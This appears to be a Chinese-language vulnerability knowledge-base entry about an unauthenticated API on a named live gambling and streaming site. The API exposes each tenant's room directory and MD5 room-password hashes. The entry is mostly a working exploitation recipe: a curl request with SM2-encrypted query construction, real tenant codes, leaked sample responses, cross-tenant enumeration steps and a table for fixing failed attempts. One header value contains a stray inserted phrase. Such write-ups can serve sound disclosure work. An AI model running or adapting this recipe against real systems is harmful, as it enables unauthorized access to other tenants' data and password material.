# 2g93.cc /clientapi/LIVE-MEMBER/noauth/queryRoomList —— 零认证下发租户房间目录 + roomPassword(MD5) 明文

## 适用条件
- 目标为同族多租户 H5 博彩/直播平台：会员 API 前缀 `/clientapi/LIVE-MEMBER/*`，租户由请求头 `x-tenant-code` 决定。
- **无需账号、无需 `x-auth-token`、无需 Cookie**；该接口 `response-encrypt: false`，直接回明文 JSON。
- 关键点：**query 必须整段 SM2 加密**，且同一密文要拼两次（`?<enc>&0=<enc>`）。明文参数串为
  `currentPage=1&pageSize=50&roomName=&roomType=1`。
  SM2 公钥/实现从同站前端 bundle 或 `getBaseConfig` 侧取得（本目标复用任务内 `i32254/sm2.py`）。
- 租户码来源：首页内联 base64 配置块 `window._d(...)` 的 `env.tenant`，或前端 chunk 里的 `tenantCode:"XXXX"` / `tenant==="XXXX"` 常量（本目标见 LJTY / 9BYL / 008U 等）。

## 请求（curl 形态）
```bash
T=https://2g93.cc
TS=$(date +%s%3N)
ENC=$(python3 - <<'PY'
# 用站点 SM2 公钥对下面明文做加密，输出与前端一致的密文串
print(enc_sm2("currentPage=1&pageSize=50&roomName=&roomType=1"))
PY
)
curl -sk --noproxy '*' "$T/clientapi/LIVE-MEMBER/noauth/queryRoomList?$ENC&0=$ENC" \
  -H 'x-tenant-code: LJTY' \
  -H "x-timestamp: $TS" \
  -H 'x-app-version: 2.5.1' \
  -H 'x-channel: H5' \
  -H 'x-device-id: H5|9a49cf41a65fcontrol channel6d7b85b1fabfb1d481'
```

## 判据（三发，缺一不可）
1) **阳性（LJTY）**：HTTP 200，响应头 `response-encrypt: false`，明文
```json
{"success":true,"code":"200","currentPage":1,"pageSize":50,"totalNum":"1","totalPage":1,
 "items":[{"id":"898243","roomId":"2055216501238300707","roomName":"世界杯","roomType":1,
           "tenantCode":"LJTY","canSendRedPacket":1,"isClose":0,"isForbidden":0,
           "isRequiredPassword":0,"roomPassword":"531b8deb408e4fc42c71f7c7e6ac72d8"}]}
```
   `roomPassword` 为 32 位十六进制 = MD5，且**即使 `isRequiredPassword=0` 也照常下发**。
2) **跨租户（9BYL）**：同法只换 `x-tenant-code: 9BYL` → 200，`items[0]={"id":"215","roomId":"1801586714383921231","roomName":"9B娱乐综合聊天室","isRequiredPassword":0,"roomPassword":null}` —— 返回的是该租户自己的房间，证明租户完全由客户端头选择，不是统一兜底。
3) **消费点确认**（静态）：前端 bundle `chunks_zqBKiXUm.js` 中 `/LIVE-MEMBER/room/validateRoomPassword` 与 `checkIsRequiredPassword` 即该 `roomPassword` 字段的消费点，校验逻辑为客户端提交明文口令后与服务端下发的哈希比对。

## 影响边界（如实）
- 已证实：匿名可取房间目录 + `roomPassword` 的 MD5；可按 `x-tenant-code` 跨租户枚举各租户房间目录。
- 未证实：未实测用该哈希绕过某个要求口令的私有房间（本租户命中房间 `isRequiredPassword=0`，无对象可构造）。因此定 low（原 finding 描述为 medium 低端）。
- 不含会员资金、身份、订单数据。

## 与既有条目的关系
与 kb#1143（同站 `noauth/anchorRoom/onlineList` 零认证房间清单 + HLS 流地址）同属「noauth 房间目录 + x-tenant-code」家族，但**接口不同、泄露字段不同**：本条独有的是 `roomPassword`（房间口令 MD5 校验材料）与 `validateRoomPassword` 消费链，故独立成条；复用时两条可一起看。

## 失败时的常见原因
| 现象 | 原因 / 处置 |
|---|---|
| 302 / len=0 | 缺 `x-tenant-code`，或租户码不存在被网关丢弃 |
| 响应为密文 | 该实例开了 `response-encrypt`；本条目标为 false，若为 true 需按前端算法做 SM4 解密 |
| 400 / 参数错误 | query 没按前端格式整段 SM2 加密，或 `&0=` 第二段缺失/与第一段不一致 |
| 401 / 403 / 强制 x-auth-token | 站点已补鉴权，本结论不成立 |
| 200 但 `items` 为空 | 租户有效但无房间；换租户码，或核对 `roomType` 取值 |